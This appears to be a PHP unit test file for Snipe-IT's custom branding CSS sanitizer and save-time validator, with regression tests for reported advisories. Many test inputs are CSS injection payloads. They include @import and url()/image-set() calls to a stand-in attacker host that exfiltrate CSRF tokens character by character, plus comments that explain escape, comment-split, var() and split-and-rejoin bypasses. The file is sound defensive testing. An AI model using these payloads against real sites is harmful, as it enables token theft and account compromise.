<?php

namespace Tests\Unit\Models;

use App\Models\Setting;

function withCustomCss(string $css): string
{
    $settings = Setting::getSettings();
    $settings->custom_css = $css;
    $settings->save();

    return $settings->show_custom_css();
}

test('plain css passes through unchanged', function () {
    $out = withCustomCss('.nav > li { color: #ff0000; }');

    expect($out)->toContain('.nav > li');
    expect($out)->toContain('#ff0000');
});

test('double quoted selector survives', function () {
    $out = withCustomCss('input[name="_token"] { display: none; }');

    expect($out)->toContain('name="_token"');
});

test('import at rule is stripped', function () {
    $out = withCustomCss('@import url("https://attacker.example/exfil.css");');

    expect($out)->not->toContain('@import');
    expect($out)->not->toContain('attacker.example');
});

test('import at rule stripped case insensitive', function () {
    $out = withCustomCss('@IMPORT "https://attacker.example/exfil.css";');

    expect($out)->not->toContain('IMPORT');
    expect($out)->not->toContain('attacker.example');
});

test('external url is stripped', function () {
    $out = withCustomCss('body { background: url("https://attacker.example/track.png"); }');

    expect($out)->not->toContain('attacker.example');
});

test('protocol relative url is stripped', function () {
    $out = withCustomCss('body { background: url(//attacker.example/track.png); }');

    expect($out)->not->toContain('attacker.example');
});

test('data uri is stripped', function () {
    $out = withCustomCss('body { background: url(data:image/png;base64,AAAA); }');

    expect($out)->not->toContain('data:');
});

test('relative url is preserved', function () {
    $out = withCustomCss('.brand { background: url("/uploads/logo.png"); }');

    expect($out)->toContain('/uploads/logo.png');
});

test('html tags are stripped', function () {
    $out = withCustomCss('body { color: red; }<script>alert(1)</script>');

    // Inner text ("alert(1)") survives strip_tags but is harmless inside
    // <style>, since the CSS parser skips unrecognized tokens. What
    // matters is that no HTML tag boundary reaches the layout.
    expect($out)->not->toContain('<script');
    expect($out)->not->toContain('</script');
    expect($out)->not->toContain('<');
});

test('attribute selector csrf exfil payload is neutered', function () {
    $payload = 'input[name="_token"][value^="a"] { background: url("https://attacker.example/?t=a"); }';

    $out = withCustomCss($payload);

    expect($out)->not->toContain('attacker.example');
});

test('empty custom css returns empty string', function () {
    $out = withCustomCss('');

    expect($out)->toBe('');
});

// The regex previously required at least one whitespace character
// between @import and the following token. CSS tokenizes @import
// followed by a string, url(), or ident as a valid at-rule with
// no whitespace required, so the bare-quote form below reached
// the browser untouched under the old pattern.
test('import at rule without whitespace is stripped', function () {
    $out = withCustomCss('@import"https://attacker.example/exfil.css";');

    expect($out)->not->toContain('@import');
    expect($out)->not->toContain('attacker.example');
});

// CSS strips comments during tokenization, so @import/*x*/"url"
// is equivalent to @import "url". The previous \s+ pattern didn't
// treat comment tokens as whitespace, so the payload survived.
test('import at rule with comment between is stripped', function () {
    $out = withCustomCss('@import/*comment*/"https://attacker.example/exfil.css";');

    expect($out)->not->toContain('@import');
    expect($out)->not->toContain('attacker.example');
});

// url() values are subject to CSS escape decoding. `\2F` decodes
// to `/`, so `\2F\2F attacker.example` becomes `//attacker.example`
// at browser render time. The scheme regex previously ran against
// the raw pre-decode literal and missed the bypass.
test('backslash hex escaped protocol relative url is stripped', function () {
    $out = withCustomCss('body { background: url("\2F\2F attacker.example/track.png"); }');

    expect($out)->not->toContain('attacker.example');
});

// Second CSS escape shape: `\X` where X is any non-hex char
// produces X literally. `\/\/attacker.example` decodes to
// `//attacker.example`. Same class of bypass, different escape form.
test('backslash char escaped protocol relative url is stripped', function () {
    $out = withCustomCss('body { background: url("\/\/attacker.example/track.png"); }');

    expect($out)->not->toContain('attacker.example');
});

// GHSA-gc22-r333-8q45 regression coverage. The reporter's PoC:
// CSS lets you write hex escapes inside identifiers, so
// `@\69 mport` (where `\69 ` is the hex escape for 0x69 = 'i')
// parses as `@import` in a browser but did not match the
// source-text regex looking for the literal `@import`. The fix
// refuses any CSS containing a backslash outright, matching the
// posture the url() guard was already using for its own escape
// bypass class.
test('import at rule with hex escaped ident is stripped', function () {
    $out = withCustomCss('@\69 mport"https://attacker.example/exfil.css";');

    expect($out)->not->toContain('attacker.example');
    expect($out)->not->toContain('mport');
});

// Full six-digit hex escape variant of the same bypass class.
// `\000069` also decodes to 'i'. Rejecting all backslashes covers
// every hex escape length CSS accepts.
test('import at rule with full hex escaped ident is stripped', function () {
    $out = withCustomCss('@\000069mport"https://attacker.example/exfil.css";');

    expect($out)->not->toContain('attacker.example');
    expect($out)->not->toContain('mport');
});

// CSS strips comments during tokenization at every position except
// inside strings, so `@im/*c*/port` parses as `@import` even though
// no version of the source-text regex could ever match that literal.
// The fix strips comments before running the regex.
test('import at rule with comment inside keyword is stripped', function () {
    $out = withCustomCss('@im/*c*/port "https://attacker.example/exfil.css";');

    expect($out)->not->toContain('attacker.example');
    expect($out)->not->toContain('@import');
});

// Positive control: legitimate CSS with a comment should still
// render (comments are stripped before sanitizing, but the
// surrounding CSS survives).
test('legitimate css with comments is preserved', function () {
    $out = withCustomCss("/* branding header */\nbody { color: #ff0000; }\n/* end */");

    expect($out)->toContain('body');
    expect($out)->toContain('#ff0000');
});

// Positive control: any CSS containing a backslash is rejected
// wholesale, matching the docstring on the new guard. This is a
// trade-off flagged in the fix comment: legitimate CSS with escape
// sequences (rare in branding) is refused, and the operator sees
// an empty output rather than partially-sanitized input.
test('css with stray backslash is rejected', function () {
    $out = withCustomCss('body { content: "hi\\A world"; }');

    expect($out)->toBe('');
});

// GHSA-v279-2q6w-g8j4 regression coverage. The old denylist
// required `//` after the scheme (matching only `http://`,
// `https://`, or `//`). `http:host:port/path` shapes carry a
// scheme with no authority slashes, so they slipped past. A
// browser still resolves this to a cross-origin fetch when the
// page scheme differs from the URL scheme (an https page loading
// `http:evil` becomes a cross-origin GET). Fix converts the check
// to a scheme allowlist that rejects anything starting with a
// URI scheme or `//`.
test('scheme only url without authority slashes is stripped', function () {
    $out = withCustomCss('body { background: url(http:127.0.0.1:9931/bg); }');

    expect($out)->not->toContain('127.0.0.1');
    expect($out)->not->toContain('9931');
});

// Same class, https variant.
test('scheme only https url without authority slashes is stripped', function () {
    $out = withCustomCss('body { background: url(https:attacker.example:443/bg); }');

    expect($out)->not->toContain('attacker.example');
});

// Other schemes the old denylist didn't enumerate. The allowlist
// rejects every scheme uniformly, so `mailto:`, `ftp:`, `file:`,
// and any future custom scheme (`chrome:`, `about:`, etc.) all
// get rejected without needing explicit enumeration.
test('arbitrary scheme urls are stripped', function () {
    foreach (['mailto:test@example.com', 'ftp://example.com/foo', 'file:///etc/passwd', 'chrome://settings'] as $scheme) {
        $out = withCustomCss('body { background: url('.$scheme.'); }');
        $this->assertStringNotContainsString($scheme, $out, "Expected `{$scheme}` to be stripped from url() value.");
    }
});

// Positive control: legitimate same-origin relative URLs continue
// to render. Branding assets uploaded through the settings UI
// land under /uploads/, so the primary legitimate reference shape
// is a root-relative path starting with a single `/`.
test('root relative upload path is preserved', function () {
    $out = withCustomCss('body { background: url(/uploads/logos/branding.png); }');

    expect($out)->toContain('/uploads/logos/branding.png');
});

// Positive control: relative paths (no leading slash) also pass,
// for CSS that references sibling paths relative to its own base
// URL. Same-origin by construction.
test('relative path is preserved', function () {
    $out = withCustomCss('body { background: url(images/logo.png); }');

    expect($out)->toContain('images/logo.png');
});

// Regression for the HusseinTahaSEC report (incomplete fix of
// GHSA-v279-2q6w-g8j4). The url() allowlist tightening missed
// the sibling CSS image-loading primitives image(), image-set(),
// cross-fade(), and the -webkit- variants. All of them reach the
// same external-resource fetch primitive the url() allowlist
// exists to gate, so a superuser could plant
// `input[name="_token"][value^="a"] { background-image: image-set("https://attacker/a"); }`
// and exfiltrate CSRF tokens character-by-character via
// attribute-selector rules. Fix strips every non-url()
// image-loading function call entirely, since legitimate
// custom-branding CSS uses url() for logos.
test('image set function is stripped', function () {
    $out = withCustomCss('body { background-image: image-set("https://attacker.example/a" 1x, "https://attacker.example/b" 2x); }');

    expect($out)->not->toContain('image-set');
    expect($out)->not->toContain('attacker.example');
});

test('image function is stripped', function () {
    $out = withCustomCss('body { background-image: image("https://attacker.example/exfil"); }');

    expect($out)->not->toContain('image(');
    expect($out)->not->toContain('attacker.example');
});

test('webkit image set function is stripped', function () {
    // -webkit-image-set is the vendor-prefixed sibling of image-set
    // and reaches the same fetch primitive. Older Safari / Chrome
    // honor it. Must be stripped alongside the unprefixed form.
    $out = withCustomCss('body { background: -webkit-image-set(url("https://attacker.example/a") 1x); }');

    expect($out)->not->toContain('-webkit-image-set');
    expect($out)->not->toContain('attacker.example');
});

test('cross fade function is stripped', function () {
    // cross-fade can take image() or image-set() as children, so
    // leaving it unstripped would let an attacker nest the real
    // fetch call inside a cross-fade wrapper and bypass stripping
    // of the inner. The outer-function strip handles the whole
    // function call via balanced-paren walking.
    $out = withCustomCss('body { background-image: cross-fade(url("https://attacker.example/a") 50%, url("https://attacker.example/b") 50%); }');

    expect($out)->not->toContain('cross-fade');
    expect($out)->not->toContain('attacker.example');
});

test('attribute selector image set csrf exfil payload is neutered', function () {
    // Reporter's PoC verbatim. Simulated attribute-based token
    // exfil shape, demonstrates image-set() stripped before any
    // url inside gets a chance to run through the allowlist.
    $out = withCustomCss(
        'input[name="_token"][value^="a"] { background-image: image-set("https://attacker.example/c?a"); }'
        .'input[name="_token"][value^="b"] { background-image: image-set("https://attacker.example/c?b"); }'
        .'* { background-image: image("https://attacker.example/ping"); }'
    );

    expect($out)->not->toContain('attacker.example');
    expect($out)->not->toContain('image-set');
    expect($out)->not->toContain('image(');
});

test('var indirection through custom property is blocked', function () {
    /*
     * GHSA-gmvp-6qh3-5xm6: Reporter's PoC. `url()` scheme check sees
     * `var(--b)` which has no scheme literal, but the browser resolves
     * the variable at computed-value time and fetches the stashed URL.
     */
    $out = withCustomCss(':root{--b:"https://attacker.example/p"}body{background:url(var(--b))}');

    expect($out)->not->toContain('attacker.example');
    expect($out)->not->toContain('--b');
    expect($out)->not->toContain('var(');
});

test('custom property declaration alone is blocked', function () {
    /*
     * A planter could override one of Snipe-IT's own :root variables
     * to redirect any builtin rule that reads it, so refuse the
     * declaration shape outright even without a visible url().
     */
    $out = withCustomCss(':root { --primary-color: red; } .nav { color: black; }');

    expect($out)->toBe('');
});

test('reading an existing variable still works', function () {
    /*
     * Admin branding CSS legitimately reads existing Snipe-IT
     * variables (e.g. to recolor nav elements). The fix must not
     * break that use case.
     */
    $out = withCustomCss('.nav > li { color: var(--primary-color); }');

    expect($out)->toContain('var(--primary-color)');
});

test('var inside url argument rejects the whole stored value', function () {
    // The read-time backstop no longer tries to salvage partial CSS
    // when a forbidden construct is detected. If any url() value
    // resolves through var(), the entire stored value returns empty.
    // Primary defense (SafeBrandingCss rule) blocks this at save
    // time so legitimate admins see an explicit error instead of
    // silently losing their whole custom CSS.
    $out = withCustomCss('body { background: url(var(--existing-color)); color: red; }');

    expect($out)->toBe('');
});

test('image-set in stored value rejects the whole stored value', function () {
    // Same shape: any image-loading function in the stored value
    // causes the backstop to empty the whole output rather than
    // selectively strip. The save-time rule normally prevents this
    // from being stored in the first place.
    $out = withCustomCss('body { background: image-set(url("https://attacker.example/a") 1x, url("https://attacker.example/b") 2x); color: red; }');

    expect($out)->toBe('');
});

test('control bytes in url argument are rejected', function (string $payload) {
    $out = withCustomCss($payload);

    expect($out)->not->toContain('attacker.example');
})->with([
    'vertical tab before scheme' => ["body { background: url(\"\x0Bhttps://attacker.example/x\"); }"],
    'null byte before scheme' => ["body { background: url(\"\x00https://attacker.example/x\"); }"],
    'SOH before scheme' => ["body { background: url(\"\x01https://attacker.example/x\"); }"],
    'unit separator before scheme' => ["body { background: url(\"\x1Fhttps://attacker.example/x\"); }"],
    'DEL before scheme' => ["body { background: url(\"\x7Fhttps://attacker.example/x\"); }"],
    'control byte inside path' => ["body { background: url(\"https://attacker.example/\x0Bexfil\"); }"],
]);

// Split-and-rejoin bypass regression: the sanitizer's @import pass,
// image-loading-function stripper, and url() allowlist each remove
// exactly the span they match. A planter who splits a forbidden
// construct around the exact substring the pass matches leaves
// untouched outer fragments that rejoin into a brand-new instance
// of the same construct. Fixed-point iteration over the three
// passes catches the rejoined construct on the next pass.

test('import keyword split around a dummy import is not reconstructed', function () {
    // Pass 1 strips the inner "@import x;", leaving "@im" + "port \"URL\";"
    // which rejoin to "@import \"URL\";". Pass 2 strips the rejoined
    // instance.
    $out = withCustomCss('@im@import x;port "https://attacker.example/exfil.css";');

    expect($out)->not->toContain('@import');
    expect($out)->not->toContain('attacker.example');
});

test('image-set keyword split around a dummy image() call is not reconstructed', function () {
    // The image-function stripper removes "image(a)", leaving
    // "image-" + "set(\"URL\" 1x)" which rejoin to "image-set(\"URL\" 1x)".
    $out = withCustomCss('input{background-image:image-image(a)set("https://attacker.example/x.png" 1x)}');

    expect($out)->not->toContain('image-set');
    expect($out)->not->toContain('attacker.example');
});

test('url() callback rejecting a javascript scheme does not manufacture a new import', function () {
    // The url() allowlist rejects "url(javascript:x)", leaving
    // "@" + "import \"URL\";" which rejoin to "@import \"URL\";".
    // The @import pass on the next iteration catches the rejoined form.
    $out = withCustomCss('@url(javascript:x)import "https://attacker.example/escalated.css";');

    expect($out)->not->toContain('@import');
    expect($out)->not->toContain('attacker.example');
});

test('image function split variants are all caught', function (string $payload) {
    $out = withCustomCss($payload);

    expect($out)->not->toContain('attacker.example');
})->with([
    'image split around image()' => ['body{background:image-image(dummy)set("https://attacker.example/x" 1x)}'],
    'cross-fade split around image()' => ['body{background:cross-image(dummy)fade(url("https://attacker.example/x"), url("https://attacker.example/y"))}'],
    'webkit prefix split' => ['body{background:-webkit-image-image(dummy)set("https://attacker.example/x" 1x)}'],
]);

test('fixed-point iteration terminates on legitimate css', function () {
    // Regression guard: ordinary CSS without any strippable construct
    // should pass through unchanged after exactly one iteration (the
    // string equality check breaks the loop immediately).
    $plain = 'body { color: #ff0000; background: #ffffff; } .nav > li { margin: 0; }';
    $out = withCustomCss($plain);

    expect($out)->toBe($plain);
});

test('deeply nested planter payload terminates within the iteration cap', function () {
    // An attacker trying to force a pathological iteration count
    // can't sneak past the cap because every pass is strictly
    // subtractive. Even layered splits converge fast.
    $payload = '@im@im@import a;port b;port "https://attacker.example/deep.css";';
    $out = withCustomCss($payload);

    expect($out)->not->toContain('@import');
    expect($out)->not->toContain('attacker.example');
});

// Write-time validation via App\Rules\SafeBrandingCss. Primary
// defense: forbidden constructs are rejected at the settings POST
// handler before they can enter the DB, so the admin sees an
// explicit error instead of silent stripping (or the split-rejoin
// bypass class that bit the read-time sanitizer).
use App\Rules\SafeBrandingCss;
use Illuminate\Support\Facades\Validator;

function assertCssRejected(string $css, string $expectedMessageSubstring): void
{
    $validator = Validator::make(['custom_css' => $css], [
        'custom_css' => ['nullable', new SafeBrandingCss],
    ]);

    expect($validator->fails())->toBeTrue();
    expect($validator->errors()->first('custom_css'))->toContain($expectedMessageSubstring);
}

function assertCssAccepted(string $css): void
{
    $validator = Validator::make(['custom_css' => $css], [
        'custom_css' => ['nullable', new SafeBrandingCss],
    ]);

    expect($validator->fails())->toBeFalse();
}

test('save-time rule rejects @import', function () {
    assertCssRejected('@import "https://attacker.example/x.css";', '@import');
});

test('save-time rule rejects @import hidden by comment split', function () {
    // `@im/*c*/port` tokenizes to `@import` in a browser. Strip
    // comments before the keyword check so the detector sees the
    // same token the browser will.
    assertCssRejected('@im/*c*/port "https://attacker.example/x.css";', '@import');
});

test('save-time rule rejects @import hidden by split-and-rejoin payload', function () {
    // Written-input contains the literal `@import` substring, so
    // the keyword regex catches it even though the admin split it
    // around a dummy `@import x;` the old sanitizer would have
    // removed.
    assertCssRejected('@im@import x;port "https://attacker.example/x.css";', '@import');
});

test('save-time rule rejects image-set hidden by split-and-rejoin payload', function () {
    assertCssRejected('input{background-image:image-image(a)set("https://attacker.example/x.png" 1x)}', 'image');
});

test('save-time rule rejects url()-callback-manufactured @import payload', function () {
    // The deeper defense: either the url() allowlist rejects the
    // javascript: scheme first, or the @import substring check
    // catches the manufactured rejoin. Either rejection closes the
    // reporter's split-and-rejoin class.
    $validator = Validator::make(
        ['custom_css' => '@url(javascript:x)import "https://attacker.example/x.css";'],
        ['custom_css' => ['nullable', new SafeBrandingCss]],
    );

    expect($validator->fails())->toBeTrue();
});

test('save-time rule rejects a url() value with https scheme', function () {
    assertCssRejected('body { background: url("https://attacker.example/x.png"); }', 'url()');
});

test('save-time rule rejects a url() value with javascript scheme', function () {
    assertCssRejected('body { background: url("javascript:alert(1)"); }', 'url()');
});

test('save-time rule rejects a backslash anywhere in the input', function () {
    assertCssRejected('body { background: url("\\2F\\2F attacker.example/x"); }', 'backslash');
});

test('save-time rule rejects a custom property declaration', function () {
    assertCssRejected('body { --x: red; color: var(--x); }', 'custom properties');
});

test('save-time rule rejects image(), image-set(), and cross-fade() directly', function (string $payload) {
    assertCssRejected($payload, 'image');
})->with([
    'image' => ['body { background: image("x.png"); }'],
    'image-set' => ['body { background: image-set("x.png" 1x); }'],
    'cross-fade' => ['body { background: cross-fade(url(a), url(b), 0.5); }'],
    'webkit-image-set' => ['body { background: -webkit-image-set("x.png" 1x); }'],
]);

test('save-time rule accepts ordinary same-origin CSS', function () {
    assertCssAccepted('.nav > li { color: #ff0000; background: url(/uploads/logos/foo.png); }');
});

test('save-time rule accepts an empty value', function () {
    assertCssAccepted('');
});

test('save-time rule accepts CSS with comments and whitespace', function () {
    assertCssAccepted(<<<'CSS'
    /* Branding tweaks for the sidebar */
    .sidebar-menu > li.active > a {
        color: #ff0000;
    }
    CSS);
});

test('save-time rule accepts a relative-path url() value', function () {
    assertCssAccepted('.logo { background: url("/uploads/logos/foo.png"); }');
});
